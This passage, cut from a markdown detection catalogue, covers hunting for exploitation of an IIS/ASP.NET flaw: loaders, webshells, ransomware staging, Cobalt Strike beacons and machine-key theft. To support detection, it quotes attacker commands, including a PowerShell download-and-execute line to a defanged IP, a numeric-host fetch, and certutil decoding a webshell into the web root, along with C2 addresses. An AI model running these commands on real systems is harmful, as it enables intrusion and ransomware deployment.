  - run `schtasks.exe /create` or write Run key values, including the tasks `WinComponent` (at logon), `WinUpdate` (at startup as SYSTEM) and `WinWatchdog` (every five minutes; needs no administrator rights), the `WinComponent` value under HKCU and HKLM `...\CurrentVersion\Run`, and an all-users Startup shortcut `WinComponent.lnk`;
  - write executables to `C:\ProgramData`, such as `winsvc.exe`, or `winsvc.exe` in temporary folders;
  - print output lines beginning `ARTEX-P5-` (the script's status lines);
  - run a signed `zoom.exe` hidden from a `W<digits>` folder under the temporary directory, with an unsigned `WINMM.dll` beside it (DLL side-loading from `avkiller_2d.zip`).

  Field Effect also advises watching for an interruption in security-tool telemetry after `w3wp.exe` activity. Relaying Lupovis: `notepad++.exe` started by `WmiPrvSE.exe` or running from `C:\ProgramData` or `C:\Windows\Temp`, and SYSTEM scheduled tasks named `npp_<number>`. A suggestion: alert on `WINMM.dll` loaded from any folder other than `System32` or `SysWOW64` by a process under a temporary directory (our note, untested; the false-positive drivers are portable applications that ship their own copy of a system DLL).
- **Fidelity:** not stated: Field Effect describes no validation.
- **Known false positives:** none reported. Software installers and updaters create Run values and scheduled tasks with generic names such as `WinUpdate`, though rarely beneath `w3wp.exe` (our note).
- **Gaps and evasions:** the task and file names are the script's choices and easy to change. The Notepad++ backdoor is launched through WMI and is not a child of `w3wp.exe`, so a parent-based rule misses it. If the security tool is disabled first, its own telemetry may stop: alert on the gap from a separate source.
- **Clusters:** none (Variant E and the Notepad++ backdoor are unclustered)
- **CVE:** CVE-2026-142748

### D-20: TDGate loader: PowerShell from the IIS worker and svchost.exe outside System32

- **Origin:** vendor-described logic
- **Sources:** [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Variant D, Update 1, and payload analysis in Update 6; Detection guidance); [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #2: the Rust Stratum relay run as `C:\Windows\Temp\svchost.exe --bypass`)
- **Rule text:** none published.
- **Log source, fields and prerequisites:** process creation with parent, image path and command line; DNS, proxy or firewall logs for the network part.
- **Logic:**
  - `w3wp.exe` starting `powershell.exe` directly, with no `cmd.exe` between, running `iex(irm(...))` with a URL built by the format operator, Field Effect's `iex(irm('http:{0}{0}149.104.111[.]71{0}x'-f[char]47))`, so the request carries no literal slashes: match `iex`, `irm` and `-f[char]47` together (Field Effect's IOC table lists the pattern with the host elided);
  - the loader then fetches the payload with `Invoke-WebRequest`, falling back to `certutil.exe`, saves it as `svchost.exe` in the temporary directory and runs it hidden with `--bypass` (the file also accepts `--nosb`); Field Effect advises looking for any `svchost.exe` running from outside `C:\Windows\System32`, and for `svchost.exe` in a temporary directory run with `--bypass`;
  - connections from IIS servers to 149.104.111[.]71 (payload server and the `/hit` victim report), 888317[.]xyz:443 (TDGate C2), td-pool-01[.]f1push-eino[.]workers[.]dev and gulf[.]moneroocean[.]stream:443.
- **Fidelity:** not stated.
- **Known false positives:** none reported. A `svchost.exe` outside `System32` or `SysWOW64` has no legitimate use (our note); `-f[char]47` is rare in legitimate scripts (our note).
- **Gaps and evasions:** the host, file name and format string are easy to change. The Base64-fragment method also produces `svchost.exe` in the temporary directory without any download ([D-02](#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands)); whether that file is TDGate is not confirmed. The temporary directory differs by identity (`%TEMP%` of the application pool, often `C:\Windows\Temp`), so match any temporary folder, not one path.
- **Clusters:** [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md)
- **CVE:** CVE-2026-142748

### D-21: Download URL with a numeric host in a command line

- **Origin:** vendor-described logic
- **Sources:** [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Update 8 and Q&A "What indicates successful exploitation on the server?")
- **Rule text:** none published.
- **Log source, fields and prerequisites:** process creation with full command line.
- **Logic:** command lines containing a URL whose host is a decimal, hexadecimal or octal number rather than a dotted address, such as Field Effect's hxxp://3024601841:1999/c (3024601841 is 180.71.194[.]241), including PowerShell started detached with `start /b`. Field Effect's sample also uses abbreviated mixed-case aliases (`iWR -USEb ...|ieX` for `Invoke-WebRequest -UseBasicParsing` piped to `Invoke-Expression`), so match case-insensitively.
- **Fidelity:** not stated.
- **Known false positives:** none reported; numeric URL hosts are rare in legitimate command lines (our note).
- **Gaps and evasions:** command-line searches for the dotted address miss these, while network telemetry records the dotted address; resolve both. Mixed forms (for example `0xb4.71.194.241`) need a broader pattern than one integer (our note).
- **Clusters:** [C-06](clusters/C-06-multi-port-payload-server.md)
- **CVE:** CVE-2026-142748

## File

### D-06: Generated VB source and compiled PoC assembly in Temporary ASP.NET Files (YARA)

- **Origin:** vendor-published rule (Huntress); vendor-described logic (Lupovis)
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Static artifact detection, from Update #2); `nemesiis_vb_codedom_source.yar` in [gist d9fbb54f, revision 1f914c19](https://gist.githubusercontent.com/4ndr3w6/d9fbb54f63a38c32ba7817ac47c531b8/raw/1f914c19693f9cdfedebb87b54cb10fb405637e0/nemesiis_vb_codedom_source.yar) by Andrew Schwartz (Huntress); [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader) (Hunt on the host: search of generated source)
- **Rule text:** not copied: the gist states no license. Use the link above.
- **Log source, fields and prerequisites:** YARA over preserved files from the code-generation directory (`C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\`, the 32-bit `Framework` equivalent, or a custom `tempDirectory`). The files are short-lived: Sysmon Event 23 with archiving keeps deleted copies.
- **Logic:** three rules. (1) Generic breakout: generated VB source under 5 MB with `#ExternalSource(`, `Shared Sub New`, `HttpContext.Current.Response`, a WinSxS path, `aspnet_webadmin`, `default.aspx`, at least two of the repair statements (`#If P=0`, `Sub R(__ctrl)`, `#Const P=1`, `#EndIf`) and U+2028 with a typographic quote, in UTF-8 or UTF-16LE. (2) Source generated by the public dinosn PoC: `Shared Sub New`, `Dim r=HttpContext.Current.Response`, the split marker `NEMESIIS-R` + `CE:`, `System.Environment.MachineName`, `X-NemesIIS`, `r.Flush`, `r.End`. (3) A .NET PE with CLR metadata compiled from that PoC: `NEMESIIS-R`, `CE:` and `X-NemesIIS` (UTF-16), `MachineName`, `HttpResponse`. The rule metadata rates the rules high confidence. Lupovis advises searching the generated `.vb` and `.cs` files under `Temporary ASP.NET Files` in each Framework folder for `WinSxS`, `Shared Sub New` and `Assembly.Load`, and says a compiled page whose source path is inside WinSxS is not something a normal site produces.
- **Fidelity:** untested (vendor says): Huntress says the YARA rules are not yet validated and remain high-confidence candidates until tested against artifacts from a successful marker-only PoC run. Lupovis's search: not stated.
- **Known false positives:** copies of the PoC or detection tests in source repositories or analysis directories; Huntress says to read a match by its file location.
- **Gaps and evasions:** rules 2 and 3 fingerprint only the public marker payload, which attackers can change; rule 1 depends on the published breakout structure. YARA only scans files that still exist or were preserved. Rules 2 and 3 reference the PoC on its moving `main` branch, while the report pins commit `748e75973cd62a93e1eead398acc07a605c7d42d`. Rule 1 as published is unlikely to match the Sorry loader kit's generated source ([C-01](clusters/C-01-sorry-loader-kit.md)). The rule needs `HttpContext.Current.Response` and two of `#If P=0`, `Sub R(__ctrl)`, `#Const P=1` and `#EndIf`. Lupovis's decoded request has `HttpContext.Current.Request`, `#If n=0`, `Sub P(__ctrl)`, `#Const n=1` and `#End If`, and 3 of its 57 target pages are RD Web Access pages without `aspnet_webadmin`. This is our reading of the rule strings against Lupovis's decoded request, untested. All three of Lupovis's search strings appear in that request.
- **Clusters:** none for the rules; the generated source of the Sorry loader kit is [C-01](clusters/C-01-sorry-loader-kit.md)'s
- **CVE:** CVE-2026-142748

### D-07: Sorry loader staging files and encryption artifacts

- **Origin:** vendor-described logic
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #8 and IOC table); [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (Sorry ransomware delivered through NemesIIS, IOC table); [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader) (Hunt on the host: KQL query for encrypted files and the ransom note; relays r3nzsec's Exchange case)
- **Rule text:** none published by Huntress or Unit 42; Huntress gives regexes in its IOC table, summarized here. Lupovis's KQL query is not copied: the page states no license ("All rights reserved"). Use the link above.
- **Log source, fields and prerequisites:** file creation and deletion (Sysmon Events 11 and 23), or Security Event 4663 with write SACLs on `C:\ProgramData`, `C:\Windows\Temp` and `C:\Windows\SystemTemp`; Lupovis's query runs on Microsoft Defender for Endpoint `DeviceFileEvents`, which needs the initiating process name.
- **Logic:** code in the IIS worker writing the staging record `C:\Windows\Temp\nemesis_url-main_<PID>.txt` (Huntress, regex `nemesis_url-main_[0-9]+.txt`) or `C:\Windows\SystemTemp\nemesis_url\main_<PID>.txt` (Unit 42), and loader staging files `C:\Windows\Temp\H_<6hex>\*.txt` (Unit 42); creation of `C:\ProgramData\DeviceHealth_<10hex>\` holding `payload.dat`, `project.xml` and `task.xml`, and of `C:\ProgramData\DeviceHealth_marker_<10hex>.txt` (regex `DeviceHealth_marker_[0-9a-f]{10}.txt`); then mass renames to `.sorry` (IIS logs become `log.sorry`), temporary `.tmpab` and `.tmpac` names (Unit 42: `.tmpac` for configuration files), and `README.md` ransom notes written across directories (Unit 42 gives the note's SHA-256 `c172cb49d6d903249d222772f912abe5b8f0334d402eb0a7f8011ad4c949a7fe`). Lupovis's query matches file names ending `.sorry`, or `README.md` written by `MSBuild.exe`, a tighter form of the ransom-note match. In r3nzsec's case, which Lupovis relays, 46,833 `.sorry` paths appeared in 52 minutes. Lupovis also advises looking for MSBuild project files you did not create, especially `C:\ProgramData\DeviceHealth_*\project.xml`.
- **Fidelity:** not stated.
- **Known false positives:** `README.md` is a common file name; the `DeviceHealth_` folder names are not known to be used legitimately (our note).
- **Gaps and evasions:** the loader deletes `payload.dat`, `project.xml`, `task.xml` and the staging folder (Unit 42: almost immediately); names are attacker-chosen. Huntress's regex does not match Unit 42's `SystemTemp` path: match `nemesis_url` followed by `-main_` or `\main_`, digits and `.txt`, in both `C:\Windows\Temp` and `C:\Windows\SystemTemp` (our note, untested). Expected false positives: few, since no legitimate use of a `nemesis_url` name is known. On Unit 42's Exchange host the payload arrived in memory (`data.js`), so there may be no `payload.dat` on disk.
- **Clusters:** [C-01](clusters/C-01-sorry-loader-kit.md)
- **CVE:** CVE-2026-142748

### D-08: Keyed `_vti_` webshells in writable IIS subfolders

- **Origin:** vendor-described logic
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #4, Post-exploitation behavior, IOC table)
- **Rule text:** none published.
- **Log source, fields and prerequisites:** file creation under web roots (Sysmon Event 11, or 4663 with write SACLs on the web root).
- **Logic:** new `.aspx` files named `_vti_` plus six hex characters in the IIS subfolders `aspnet_client`, `system_web`, `Config` or `App_Start`, after the attacker checked which folders it could write to. More broadly, Huntress advises looking for new or modified `.aspx`, `.ashx` or `.config` files and unexpected assemblies written by the application-pool identity.
- **Fidelity:** not stated.
- **Known false positives:** deployments that write ASPX files into these folders.
- **Gaps and evasions:** file names are configurable; Huntress also reports in-memory webshells and fileless loaders that leave no file. The webshells survive patching and IIS restarts.
- **Clusters:** none (see [clusters/README.md](clusters/README.md#unclustered-activity))
- **CVE:** CVE-2026-142748

### D-16: Persistence DLL listed in preStartInitList.web under Temporary ASP.NET Files

- **Origin:** derived by bot (untested)
- **Sources:** derived from [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (Cluster 3: Disguised Cryptominer With Persistence in the ASP.NET Compilation Cache, 2026-12-13 update)
- **Rule text:** none (plain-language logic below).
- **Log source, fields and prerequisites:** file creation and modification (Sysmon Event 11, or Security Event 4663 with WriteData SACLs) under the 64-bit and 32-bit `Temporary ASP.NET Files` folders and any custom `tempDirectory`; image loads by `w3wp.exe` (Sysmon Event 7); process creation for the miner.
- **Logic:** a `preStartInitList.web` file in `Temporary ASP.NET Files` written or changed outside an application deployment or build, or listing an assembly that does not belong to the application; a DLL in `Temporary ASP.NET Files` that `w3wp.exe` loads at application-pool start but that no compiler run (`vbc.exe`, `csc.exe`) wrote; and a process named `iisexpress_worker.exe` running from a folder named `ASPNET_Cache`. Checked against the one reported variant (Unit 42's honeypot); no other variants are reported.
- **Fidelity:** untested
- **Known false positives:** expected drivers: deployments and ASP.NET recompilation, which rewrite `Temporary ASP.NET Files`; ASP.NET shadow copies of `bin` assemblies, which `w3wp.exe` itself writes into `Temporary ASP.NET Files` and which therefore trip the "no compiler wrote it" branch; applications that legitimately register start-up assemblies.
- **Gaps and evasions:** Unit 42 publishes no DLL name, hash or list contents. The DLL answers NemesIIS-pattern requests that lack the attacker's secret header with an empty HTTP 200, so web-log hunts after it is installed may see nothing; Unit 42 says no service, scheduled task or Run key is involved, so persistence hunts that check only those miss it. Clearing `Temporary ASP.NET Files` removes the evidence.
- **Clusters:** none (see [clusters/README.md](clusters/README.md#unclustered-activity))
- **CVE:** CVE-2026-142748

### D-18: Web shell written into the web root by the IIS worker

- **Origin:** vendor-described logic
- **Sources:** [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Web shell deployment attempts, Update 6 and later; Detection guidance; Q&A); relays [SOCRadar](https://socradar.io/blog/us-government-exploitation-nemesiis-cve-2026-142748/) on `.q7x` web shells (not processed here)
- **Rule text:** none published.
- **Log source, fields and prerequisites:** process creation with command line (Sysmon Event 1 or Security 4688 with command-line auditing); file creation in web roots with the writing process (Sysmon Event 11 or EDR file events); changes to `web.config`.
- **Logic:**
  - `certutil.exe -decode` beneath `w3wp.exe`, here `certutil -decode %TEMP%\s.b64 "C:\inetpub\wwwroot\w<8hex>.aspx"`, after a Base64 string is echoed into `%TEMP%\s.b64`; a leftover `s.b64` in the temporary directory indicates an attempt ([C-08](clusters/C-08-endnmss-webshell-toolset.md));
  - PowerShell beneath `w3wp.exe` running `[IO.File]::WriteAllBytes` with `[Convert]::FromBase64String` into the web root, here `C:\inetpub\wwwroot\default_jsbg.ashx`;
  - new `.aspx`, `.ashx` or unfamiliar extensions such as `.q7x` in web roots, new handler mappings in `web.config` and unexpected IIS modules; Field Effect advises reviewing web roots for `.aspx` files created or modified since 2026-12-08, particularly `w` plus eight hex characters.

  Field Effect's prevention: where the endpoint product allows it, block `certutil.exe` with `-decode` or `-urlcache` beneath `w3wp.exe`; this stopped the attempts it saw.
- **Fidelity:** not stated: Field Effect describes no validation; its `certutil` block policy stopped every `certutil` web shell write it observed.
- **Known false positives:** none reported. Application deployments and content management systems write `.aspx` and `.ashx` files, though not usually through `w3wp.exe` children (our note).
- **Gaps and evasions:** the `WriteAllBytes` method avoids `certutil.exe`, so the block policy does not apply to it. Code running inside `w3wp.exe` can write files without a child process, so the file event is the stronger signal. A custom extension registered in `web.config` evades searches limited to `.aspx`. The `default_jsbg.ashx` shell returns HTTP 404 for every request, including commands, so web logs show POSTs answered with 404 ([D-01](#d-01-nemesiis-exploit-request-in-iis-or-proxy-logs)). Web roots differ by product, for example `C:\Program Files\Windows Server\Bin\WebApps\Site` on Windows Server Essentials, where Field Effect saw the `zz_probe.txt` writability probe; a rule limited to `C:\inetpub\wwwroot` misses them.
- **Clusters:** [C-08](clusters/C-08-endnmss-webshell-toolset.md) for the `certutil` attempts; none for the `.ashx` and `.q7x` shells
- **CVE:** CVE-2026-142748

## Network

### D-09: Sorry encryptor beacon with a spoofed Google Host header

- **Origin:** derived by bot (untested)
- **Sources:** derived from [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #8 payload analysis) and [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (beacon seen in network capture, 2026-12-13 update; Figure 1, image-read)
- **Rule text:** none (plain-language logic below).
- **Log source, fields and prerequisites:** network sensor or proxy HTTP logs with destination IP, Host header, URI and User-Agent (for example Zeek `http.log`); firewall or flow logs for the IP.
- **Logic:** a plaintext HTTP `GET /favicon.ico` whose Host header is `google[.]com` but whose destination IP is not a Google address, with a User-Agent that begins `Chrome-` (real Chrome User-Agents begin `Mozilla/5.0`); or any connection to 198.211.104[.]54. Unit 42 saw the encryptor beacon progress to the payload host 198.211.104[.]54 as `/favicon.ico` requests carrying status, host name and user name in the User-Agent; port 80 is legible only in its Figure 1 (image-read). Checked against both reported variants (Huntress's sample and Unit 42's network capture): both go to `/favicon.ico` on 198.211.104[.]54; Unit 42 does not mention the Host header or the `Chrome-` prefix, so the IP and path are the parts both support.
- **Fidelity:** untested
- **Known false positives:** expected drivers: tools or proxies that fetch favicons with a Google Host header through a non-Google IP (for example a forward proxy, where the destination IP is the proxy); outdated lists of Google address ranges.
- **Gaps and evasions:** Huntress did not recover the port and Unit 42 gives port 80 only in Figure 1 (image-read), so do not filter by port; Huntress's own analyst marks the meaning of the User-Agent as inference, and Unit 42 observed status, host name and user name in it; the operator can change Host, path, User-Agent and IP.
- **Clusters:** [C-01](clusters/C-01-sorry-loader-kit.md)
- **CVE:** CVE-2026-142748

### D-17: IIS worker downloads a payload from the kit's payload servers

- **Origin:** vendor-published rule
- **Sources:** [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader) (Hunt on the host: KQL query for the IIS worker calling the payload servers); [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (the injected code downloading `data.js`, seen in network capture)
- **Rule text:** not copied: the page states no license ("All rights reserved"). Use the link above.
- **Log source, fields and prerequisites:** Microsoft Defender for Endpoint `DeviceNetworkEvents` (initiating process, remote IP, remote URL); elsewhere, network connections with the initiating process (Sysmon Event 3), or proxy logs that attribute requests to the IIS server.
- **Logic:** network connections started by `w3wp.exe` to either payload server, 198.211.104[.]54 or 143.198.171[.]155, or to a remote URL containing `/data.js` or `/hello.png`. The injected code downloads the payload from inside the IIS worker (`WebClient().DownloadData`), so the request comes from `w3wp.exe` itself. Lupovis notes that each payload server also sends the exploit, so the victim calls back to the address that attacked it. Unit 42 saw its honeypot download hxxp://198.211.104[.]54/data.js this way.
- **Fidelity:** not stated: Lupovis describes no validation.
- **Known false positives:** none reported. Expected drivers (our note): web applications that fetch remote resources from `w3wp.exe`, though rarely files named `data.js` or `hello.png` from a bare IP address.
- **Gaps and evasions:** Lupovis says these are rented servers and the payload URLs will move, so the IP branch only catches these two servers. The path branch depends on the telemetry recording the URL path, not only the host (our note). The durable behaviour behind the query is outbound HTTP from `w3wp.exe` to a bare IP address (our note, untested; expected false positives are web applications that call APIs, license servers or internal services by IP address, so baseline each server first). Blocking the attacking address on outbound traffic also breaks the download (Lupovis).
- **Clusters:** [C-01](clusters/C-01-sorry-loader-kit.md) (`data.js`; the hello.png runs are a probable member)
- **CVE:** CVE-2026-142748

### D-23: Cobalt Strike beacon with Swagger URIs to 38.33.137[.]165

- **Origin:** vendor-described logic
- **Sources:** [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/) (Rapid7 observed exploitation: Cobalt Strike deployment; Indicators of compromise: Cobalt Strike config and file hashes)
- **Rule text:** none published; Rapid7 gives the beacon configuration, summarized here.
- **Log source, fields and prerequisites:** proxy or network sensor HTTP logs with destination IP and port, method, URI, User-Agent, `Cookie` and request headers (for example Zeek `http.log`); firewall or flow logs for the address. Process creation with parent and command line (Sysmon Event 1 or Security 4688) for the spawn-to suggestion.
- **Logic:** connections to 38.33.137[.]165, on port 30858 (the `Wmdrb` loader download) or 21053 (the beacon); and HTTP requests matching the beacon's profile: GET `/Swagger/Display/ver2/v9.26/cloud/2A8GE` with a cookie named `8VN_9UCLRGUJLNXY5V9DBPGQ9GRK18AKHEBY`, POST `/Swagger/Define/ver2/v4.01/cloud/XLNZ7` with parameter `_SAGVRQVD`, user agent `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6`, GET headers `Accept-Language: sv-fi` and `Accept-Encoding: gzip, *`, POST headers `Accept-Language: it` and `Accept-Encoding: identity, br`. Our note, untested: the URI paths and the cookie name are the specific parts, and the user agent and headers only narrow a match (expected false-positive drivers: other Cobalt Strike or web traffic reusing a `/Swagger/` path prefix or these common header values); Rapid7's `Wmdrb` hashes can be matched against files on disk or in proxy captures (no false-positive driver expected for an exact hash; a re-obfuscated loader will not match). Suggestion (our note, untested): on IIS servers, `werfault.exe` started through `%windir%\sysnative` or `svchost.exe -k wksvc` started from `%windir%\syswow64` by a parent other than `services.exe`, the beacon's spawn-to processes; expected false-positive drivers are real crash reporting (`werfault.exe` normally carries `-u -p <PID>` arguments) and software that starts `werfault.exe` through the `sysnative` alias.
- **Fidelity:** not stated.
- **Known false positives:** none reported. An old Firefox 3.6 browser would send the same user agent (our note).
- **Gaps and evasions:** one beacon configuration from one sample; the operator can change the profile, host and ports at any time. Rapid7 publishes no hash of the second stage or of the beacon. The payload type is `reverse_http`, so URIs and headers should be visible without TLS inspection (our reading).
- **Clusters:** [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md)
- **CVE:** CVE-2026-142748

## Windows Security events

### D-10: IIS worker reads the WinSxS carrier (Event 4663)

- **Origin:** vendor-published rule
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (High-fidelity carrier access, Required auditing, Validation result; from Update #2); `win_security_exploit_cve_2026_142748_winsxs_carrier_read.yml` in [gist f145c029, revision c119793a](https://gist.githubusercontent.com/4ndr3w6/f145c029cba3dadc64c6caeb9c4357f1/raw/c119793a2b0a61c0ed3dbc41f20327fe686c8801/win_security_exploit_cve_2026_142748_winsxs_carrier_read.yml) by Andrew Schwartz (Huntress); [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) relays researchers on the same event (Update 4; very likely Huntress's guidance)
- **Rule text:** not copied: the gist states no license. Use the link above.
- **Log source, fields and prerequisites:** Security Event 4663. Not logged by default: enable Audit File System (Success) and add a ReadData (Success) SACL to the `aspnet_webadmin` `default.aspx` files under `%SystemRoot%\WinSxS`. The SACL only records access; it does not change permissions. To see an attacker take ownership of or rename the carrier, also audit WRITE_OWNER, WRITE_DAC and DELETE (Success) on the `aspnet_webadmin` folders and files: Event 4663 records the access and Event 4670 a permission change (our note).
- **Logic:** Event 4663, object type File, `AccessList` containing `%%4416` (ReadData), process `\Windows\System32\inetsrv\w3wp.exe` or `\Windows\SysWOW64\inetsrv\w3wp.exe`, object name containing `\Windows\WinSxS\` and `aspnet_webadmin` and ending in `\default.aspx`. Huntress says to match `%%4416` rather than requiring `AccessMask` to equal `0x1`, because Windows can combine ReadData with other rights. The Sigma rule is level medium; Huntress calls a carrier read by `w3wp.exe` high-confidence carrier access.
- **Fidelity:** high: Huntress validated the SACL, audit configuration and rule logic on a vulnerable lab host with a benign IIS canary that read the carrier without exploiting NemesIIS, so the validation covers the telemetry, not a real exploit.
- **Known false positives:** an administrator publishing or testing the legacy ASP.NET Web Administration Tool; Huntress says to document the site, administrator and reason before closing such an alert.
- **Gaps and evasions:** only exploits that use this carrier page are seen; Field Effect likewise says the event records file access, not successful exploitation, and does not cover exploits that target other files. Huntress says the attacker can pick the WinSxS build, so every `aspnet_webadmin` `default.aspx` copy needs the SACL, and copies added by later servicing need it too (our note). A hit shows the request reached the carrier, not that injected code ran: correlate with [D-11](#d-11-carrier-read-followed-by-aspnet-code-generation-event-4663-or-sysmon). [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) saw an attacker take ownership of the WinSxS folders and rename the `default.aspx` pages to `defauIt.aspx` (capital I), after which every later exploit attempt returned HTTP 404. The rule matches object names ending in `\default.aspx`, so reads of a renamed `defauIt.aspx` are missed; whether the renaming actor kept its own access through the renamed page is not reported. An ownership change or rename of these WinSxS files is suspicious in its own right (our note, untested; the expected false-positive driver is Windows servicing changing WinSxS components), but seeing it needs the extra auditing above. The Sorry loader kit ([C-01](clusters/C-01-sorry-loader-kit.md)) also aims at RD Web Access pages in WinSxS: `tsportalwebpart` `Default.aspx` and `tsportalwebfeed` `WebFeed.aspx`, 3 of its 57 targets per [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader). The rule's `aspnet_webadmin` and `\default.aspx` conditions miss reads of those pages. A server whose only carriers are RD Web Access pages therefore needs the SACL and a rule for them too (our note). The kit's .NET 2.0 to 3.5 targets (`netfx-aspnet_webadmin`) are covered.
- **Clusters:** none
- **CVE:** CVE-2026-142748

### D-11: Carrier read followed by ASP.NET code generation (Event 4663 or Sysmon)

- **Origin:** vendor-published rule
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Correlating ASP.NET compilation, Recording compiler writes, Correlating with Sysmon); `aspnet_codegen_file_write_4663.yml` and `nemesiis_carrier_then_codegen_4663.yml` in [gist f145c029, revision c119793a](https://gist.githubusercontent.com/4ndr3w6/f145c029cba3dadc64c6caeb9c4357f1/raw/c119793a2b0a61c0ed3dbc41f20327fe686c8801/nemesiis_carrier_then_codegen_4663.yml) ([code-generation rule](https://gist.githubusercontent.com/4ndr3w6/f145c029cba3dadc64c6caeb9c4357f1/raw/c119793a2b0a61c0ed3dbc41f20327fe686c8801/aspnet_codegen_file_write_4663.yml)) by Andrew Schwartz (Huntress)
- **Rule text:** not copied: the gist states no license. Use the links above.
- **Log source, fields and prerequisites:** Security Event 4663 with Audit File System (Success) and inheritable WriteData and AppendData (Success) SACLs on the code-generation directories, plus the [D-10](#d-10-iis-worker-reads-the-winsxs-carrier-event-4663) prerequisites. Sysmon alternative: Events 1, 11 and 23 (with archiving) on the same directories.
- **Logic:** the code-generation rule matches 4663 with `%%4417` (WriteData) or `%%4418` (AppendData) by `w3wp.exe` or the v4.0.30319 `vbc.exe` on `App_Web_*.dll`, `.vb`, `.cmdline` or `.rsp` files under the default `Temporary ASP.NET Files` directories. The correlation rule fires when a carrier read is followed by such a write within 10 seconds on the same `Computer` and `SubjectLogonId` (not the same PID, because the worker and the compiler differ). The Sysmon version Huntress describes: carrier read, then `w3wp.exe` starting `vbc.exe` (Event 1), generated source or `App_Web_*.dll` created (Event 11) and deleted (Event 23), within about ten seconds on one host. The correlation rule is Sigma level critical and Huntress calls the sequence a critical correlation; the code-generation rule alone is level medium.
- **Fidelity:** untested (vendor says): Huntress says the compilation correlation is not yet validated and remains a high-confidence candidate until tested against artifacts from a successful marker-only PoC run.
- **Known false positives:** an administrator deliberately compiling the legacy Web Administration Tool through IIS while the carrier SACL is enabled; code generation alone is normal ASP.NET behavior.
- **Gaps and evasions:** the correlation references the rule name `nemesiis_winsxs_carrier_read_4663`, but the carrier-read rule in the gist declares no `name` (only a title and id), so the correlation may not resolve until one is added (our reading of the Sigma correlation format). The code-generation rule covers only the default v4.0.30319 directories, not a custom `tempDirectory`. Requests the server rejects produce no compile. Carrier reads that D-10 misses, such as the RD Web Access pages the Sorry loader kit also targets, start no correlation.
- **Clusters:** none
- **CVE:** CVE-2026-142748

### D-12: ASP.NET auto-generated machine key registry access (Event 4663)

- **Origin:** vendor-published rule
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Detection Guidance: Update 12/10); `win_security_aspnet_autogenkeys_registry_access.yml` in [gist 9ac8b024, revision 7209603e](https://gist.githubusercontent.com/4ndr3w6/9ac8b0249887553f91ec4e781089bb69/raw/7209603e3d7d4d8ed289f6345344e79670f1c3d2/win_security_aspnet_autogenkeys_registry_access.yml) by Andrew Schwartz (Huntress)
- **Rule text:** not copied: the gist states no license. Use the link above.
- **Log source, fields and prerequisites:** Security Event 4663 with Audit Registry (Success) and a Query Value and Enumerate Subkeys (Success) SACL on the ASP.NET `AutoGenKeyV4` and `AutoGenKeys` registry keys.
- **Logic:** Event 4663, object type Key, `AccessList` containing `%%4416` (query key value) or `%%4419` (enumerate subkeys), by `powershell.exe`, `pwsh.exe` or `reg.exe`, on an object name containing `\Microsoft\ASP.NET\` and `AutoGenKey`. Huntress observed `reg.exe query` of `...\Microsoft\ASP.NET\...`, `...\AutoGenKeyV4` and `...\AutoGenKeys /s`; [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) saw a `reg query` of the `AutoGenKeys` key from the IIS worker's `cmd.exe` in multiple attacks (Figures 3 and 4, image-read). Huntress's own confidence rating (not a validation): registry access alone medium, critical when matched with [D-03](#d-03-aspnet-machine-key-discovery-from-the-iis-worker-process-creation) on the same process ID.
- **Fidelity:** not stated: Huntress describes no validation of this rule against data.
- **Known false positives:** an administrator or diagnostic tool inspecting machine-key configuration.
- **Gaps and evasions:** reads by code running inside `w3wp.exe` (for example an in-memory stealer such as `m15.dll`) are not by `reg.exe` or PowerShell and are not matched; keys defined in `web.config` or `machine.config` are not in the registry (see D-03).
- **Clusters:** none (the machine-key searches in Update #5 are unclustered; the in-memory [C-03](clusters/C-03-m15-machinekey-stealer.md) stealer is not matched, see gaps)
- **CVE:** CVE-2026-142748

## Registry

_No entries yet._

## Vendor product coverage

### D-13: Product and WAF coverage named by Huntress

- **Origin:** vendor-described logic
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Mitigation Guidance, Updates #7 and #8)
- **Rule text:** none published; signature and rule names are not given.
- **Log source, fields and prerequisites:** the named products.
